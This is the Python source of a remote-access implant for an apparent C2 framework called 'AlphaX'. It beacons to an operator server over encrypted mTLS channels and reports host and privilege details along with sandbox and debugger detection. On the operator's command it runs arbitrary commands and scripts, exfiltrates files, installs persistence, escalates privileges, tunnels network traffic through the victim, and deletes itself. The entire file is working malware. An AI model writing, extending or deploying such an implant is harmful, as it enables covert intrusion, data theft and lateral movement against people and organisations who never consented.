#!/usr/bin/env python3
"""AlphaX C2 — Python implant (single-file beacon).

Beaconing: JSON-over-HTTPS with mTLS, AES-256-GCM encrypted envelopes, and
short-lived JWTs rotated on every response. Beacon interval jitters ±50%.

This file is self-contained (crypto inlined) and only needs `aiohttp` +
`cryptography` on the target. Task handlers live in `modules/` and degrade
gracefully if that directory is not present.

Run:  python3 python_implant.py --config <path-to-config.json>
"""
import argparse
import asyncio
import base64
import getpass
import json
import logging
import os
import platform
import random
import socket
import ssl
import sys
import time

import aiohttp
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.kdf.argon2 import Argon2id
from cryptography.x509.oid import NameOID

# ------------------------------------------------------------------ crypto
def _b64e(b):
    return base64.b64encode(b).decode("ascii")


def _b64d(s):
    return base64.b64decode(s)


def _derive_key(seed, salt_b64):
    kwargs = dict(salt=_b64d(salt_b64), length=32, memory_cost=65536,
                  iterations=3, lanes=1)
    try:
        kdf = Argon2id(**kwargs)
    except TypeError:
        kdf = Argon2id(salt=_b64d(salt_b64), length=32, m_cost=65536,
                       t_cost=3, parallelism=1)
    return kdf.derive(seed.encode())


def _pack(key, obj, aad=b""):
    nonce = os.urandom(12)
    ct = AESGCM(key).encrypt(
        nonce, json.dumps(obj, separators=(",", ":")).encode(), aad)
    return {"nonce": _b64e(nonce), "ct": _b64e(ct)}


def _cn_from_cert(path):
    from cryptography import x509
    with open(path, "rb") as f:
        cert = x509.load_pem_x509_certificate(f.read())
    for attr in cert.subject:
        if attr.oid == NameOID.COMMON_NAME:
            return attr.value
    return None


class Implant:
    def __init__(self, cfg, root):
        self.cfg = cfg
        self.root = root
        self.server = cfg["server"].rstrip("/")
        self.key = _derive_key(cfg["seed"], cfg["salt_b64"])
        self.beacon_ms = int(cfg.get("beacon_ms", 5000))
        self.jitter = float(cfg.get("jitter", 0.5))
        self.token = None
        self._retire_checked = None
        self.id = cfg.get("implant_id") or _cn_from_cert(self._path(cfg["client_cert"]))
        self.sess = None
        self._ws_task = None
        self._channels = {}
        self.log = self._make_logger()

    # ------------------------------------------------------------- helpers
    def _path(self, p):
        return p if os.path.isabs(p) else os.path.join(self.root, p)

    def _make_logger(self):
        log = logging.getLogger("alphax-implant")
        if log.handlers:
            return log
        log.setLevel(logging.INFO)
        fmt = logging.Formatter(
            '{"ts":"%(asctime)s","level":"%(levelname)s","msg":"%(message)s"}')
        sh = logging.StreamHandler(sys.stderr)
        sh.setFormatter(fmt)
        log.addHandler(sh)
        try:
            lf = self._path(self.cfg.get("log_file", "logs/implant.log"))
            os.makedirs(os.path.dirname(lf), exist_ok=True)
            fh = logging.FileHandler(lf)
            fh.setFormatter(fmt)
            log.addHandler(fh)
        except Exception:
            pass
        return log

    def _log(self, level, msg):
        level = "warning" if level == "warn" else level
        getattr(self.log, level, self.log.info)("%s %s", self.id, msg)

    def next_sleep(self):
        base = self.beacon_ms / 1000.0
        low = max(1.0, base * (1 - self.jitter))
        high = min(86400.0, max(low, base * (1 + self.jitter)))
        return random.uniform(low, high)

    # -------------------------------------------------------------- network
    async def post(self, path, obj, authed=True):
        env = _pack(self.key, obj, aad=path.encode())
        if authed:
            env["jwt"] = self.token
        async with self.sess.post(self.server + path, json=env) as resp:
            if resp.status != 200:
                txt = (await resp.text())[:300]
                raise RuntimeError(f"HTTP {resp.status} {path}: {txt}")
            body = await resp.json()
        if "nonce" in body:
            inner = json.loads(AESGCM(self.key).decrypt(
                _b64d(body["nonce"]), _b64d(body["ct"]), path.encode()))
            if inner.get("jwt"):
                self.token = inner["jwt"]
            return inner
        if body.get("jwt"):
            self.token = body["jwt"]
        return body

    async def checkin(self, info):
        body = await self.post("/beacon", {"info": info})
        if body.get("sleep_ms"):
            self.beacon_ms = max(1000, min(86400000, int(body["sleep_ms"])))
        return body.get("tasks") or []

    # --------------------------------------------------------------- beacon
    async def run(self):
        ssl_ctx = ssl.create_default_context(cafile=self._path(self.cfg["ca_cert"]))
        ssl_ctx.load_cert_chain(self._path(self.cfg["client_cert"]),
                                self._path(self.cfg["client_key"]))
        connector = aiohttp.TCPConnector(ssl=ssl_ctx)
        async with aiohttp.ClientSession(connector=connector) as sess:
            self.sess = sess
            while True:
                try:
                    tasks = await self.checkin(_collect_info())
                    for t in tasks:
                        await self.handle_task(t)
                    if self._retire_checked is None or time.time() - self._retire_checked > 60:
                        self._retire_checked = time.time()
                        await self.check_retirement()
                    if self._ws_task is None or self._ws_task.done():
                        self._ws_task = asyncio.create_task(self.tunnel())
                except Exception as e:
                    self._log("warn", f"beacon failed: {e}")
                await asyncio.sleep(self.next_sleep())

    # -------------------------------------------------------------- tasks
    async def handle_task(self, t):
        ttype = t.get("type")
        try:
            args = json.loads(t.get("args") or "{}")
        except Exception:
            args = {}
        t0 = time.time()
        try:
            from modules import executor, files, persistence
        except ImportError as e:
            status, out, err = "error", None, f"modules unavailable: {e}"
        else:
            try:
                if ttype == "cmd_exec":
                    status, out, err = await executor.cmd(
                        args.get("command", ""), args.get("timeout", 120))
                elif ttype == "run_script":
                    status, out, err = await executor.run_script(
                        args.get("script", ""), args.get("lang", "python"))
                elif ttype == "file_download":
                    status, out, err = await files.exfil(self, args.get("path", ""))
                elif ttype == "file_upload":
                    status, out, err = await files.deliver(self, args)
                elif ttype == "screenshot":
                    status, out, err = await executor.screenshot()
                elif ttype == "persistence":
                    status, out, err = await persistence.manage(args)
                elif ttype == "elevate":
                    status, out, err = await executor.elevate(args)
                elif ttype == "self_destruct":
                    persistence.remove_all()
                    try:
                        os.remove(os.path.abspath(__file__))
                    except Exception:
                        pass
                    self._log("info", "self-destruct executed")
                    os._exit(0)
                elif ttype in ("keylog", "load_assembly"):
                    status, out, err = "error", None, \
                        f"{ttype}: capability excluded from this build"
                else:
                    status, out, err = "error", None, f"unknown task type: {ttype}"
            except Exception as e:
                status, out, err = "error", None, f"{type(e).__name__}: {e}"
        duration = int((time.time() - t0) * 1000)
        try:
            await self.post("/results", {
                "task_id": t["id"], "status": status,
                "output": out, "error": err, "duration_ms": duration,
            })
            self._log("info", f"task {t['id']} {ttype} -> {status} ({duration}ms)")
        except Exception as e:
            self._log("error", f"failed to post result: {e}")

    async def check_retirement(self):
        """Poll the signed retirement file; self-destruct if it verifies."""
        try:
            async with self.sess.get(self.server + "/retirement") as resp:
                if resp.status != 200:
                    return False
                data = await resp.json()
        except Exception:
            return False
        try:
            import hashlib
            import hmac as hmac_mod
            secret = hashlib.sha256(
                ("alphax-jwt:" + self.cfg["seed"]).encode()).hexdigest()
            payload = json.dumps(data.get("payload", {}),
                                 separators=(",", ":"), sort_keys=True)
            expected = hmac_mod.new(secret.encode(), payload.encode(),
                                    hashlib.sha256).hexdigest()
            if not hmac_mod.compare_digest(expected, data.get("sig", "")):
                self._log("warn", "retirement file signature invalid")
                return False
        except Exception as e:
            self._log("warn", f"retirement verify failed: {e}")
            return False
        self._log("info", "retirement file received — self-destructing")
        try:
            from modules import persistence
            persistence.remove_all()
        except Exception:
            pass
        try:
            os.remove(os.path.abspath(__file__))
        except Exception:
            pass
        os._exit(0)

    # ------------------------------------------------------ ws tunnel (socks)
    async def tunnel(self):
        ws_url = (self.server.replace("https://", "wss://")
                           .replace("http://", "ws://") + "/ws")
        try:
            async with self.sess.ws_connect(ws_url, heartbeat=30,
                                            max_msg_size=16 * 1024 * 1024) as ws:
                await ws.send_json({"type": "auth", "jwt": self.token or ""})
                async for msg in ws:
                    if msg.type != aiohttp.WSMsgType.TEXT:
                        continue
                    try:
                        obj = json.loads(msg.data)
                    except Exception:
                        continue
                    mtype = obj.get("type")
                    cid = obj.get("channel")
                    if mtype == "connect":
                        asyncio.create_task(
                            self._ws_connect(ws, cid, obj.get("host"),
                                             int(obj.get("port"))))
                    elif mtype == "data":
                        writer = self._channels.get(cid)
                        if writer:
                            try:
                                writer.write(_b64d(obj.get("data", "")))
                                await writer.drain()
                            except Exception:
                                pass
                    elif mtype == "close":
                        w = self._channels.pop(cid, None)
                        if w:
                            try:
                                w.close()
                            except Exception:
                                pass
        except Exception as e:
            self._log("warn", f"tunnel error: {e}")

    async def _ws_connect(self, ws, cid, host, port):
        try:
            reader, writer = await asyncio.open_connection(host, port)
        except Exception as e:
            try:
                await ws.send_json({"type": "connected", "channel": cid,
                                    "ok": False, "err": str(e)})
            except Exception:
                pass
            return
        self._channels[cid] = writer
        try:
            await ws.send_json({"type": "connected", "channel": cid,
                                "ok": True, "err": None})
        except Exception:
            writer.close()
            return
        try:
            while True:
                data = await reader.read(65536)
                if not data:
                    break
                await ws.send_json({"type": "data", "channel": cid,
                                    "data": _b64e(data)})
        except Exception:
            pass
        finally:
            self._channels.pop(cid, None)
            try:
                writer.close()
            except Exception:
                pass
            try:
                await ws.send_json({"type": "close", "channel": cid})
            except Exception:
                pass


# ------------------------------------------------------------------- recon
def _uptime():
    try:
        if os.path.exists("/proc/uptime"):
            with open("/proc/uptime") as f:
                return float(f.read().split()[0])
    except Exception:
        pass
    try:
        import ctypes
        return ctypes.windll.kernel32.GetTickCount64() / 1000.0
    except Exception:
        pass
    return -1


def _is_admin():
    if hasattr(os, "geteuid"):
        return os.geteuid() == 0
    try:
        import ctypes
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def _sandbox_flags():
    flags = []
    try:
        if os.path.exists("/proc/xen") or os.path.exists("/sys/hypervisor/type"):
            flags.append("hypervisor-xen")
        if os.path.exists("/proc/vz") or os.path.exists("/proc/bc"):
            flags.append("openvz")
        dmi = "/sys/devices/virtual/dmi/id/product_name"
        if os.path.exists(dmi):
            with open(dmi) as f:
                pn = f.read().strip().lower()
            if any(k in pn for k in ("virtualbox", "vmware", "qemu", "kvm", "xen")):
                flags.append("vm-product:" + pn)
        if os.cpu_count() is not None and os.cpu_count() <= 2:
            flags.append("low-cpu")
        with open("/proc/self/status") as f:
            for line in f:
                if line.startswith("TracerPid:") and int(line.split()[1]) != 0:
                    flags.append("ptraced")
    except Exception:
        pass
    if sys.platform == "win32":
        env = os.environ
        if any(k in env for k in ("VBOX", "VIRTUALBOX", "VMWARE")):
            flags.append("vm-env")
    return flags


def _collect_info():
    return {
        "hostname": socket.gethostname(),
        "user": getpass.getuser(),
        "os": f"{platform.system()} {platform.release()}",
        "arch": platform.machine(),
        "pid": os.getpid(),
        "privileged": _is_admin(),
        "uptime_s": _uptime(),
        "cwd": os.getcwd(),
        "sandbox_flags": _sandbox_flags(),
    }


def main():
    ap = argparse.ArgumentParser(description="AlphaX C2 implant")
    ap.add_argument("--config", default=None)
    args = ap.parse_args()
    root = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    cfg_path = args.config or os.path.join(root, "config", "implant.json")
    with open(cfg_path) as f:
        cfg = json.load(f)
    imp = Implant(cfg, root)
    imp._log("info", f"starting beacon={imp.beacon_ms}ms jitter={imp.jitter}")
    try:
        asyncio.run(imp.run())
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
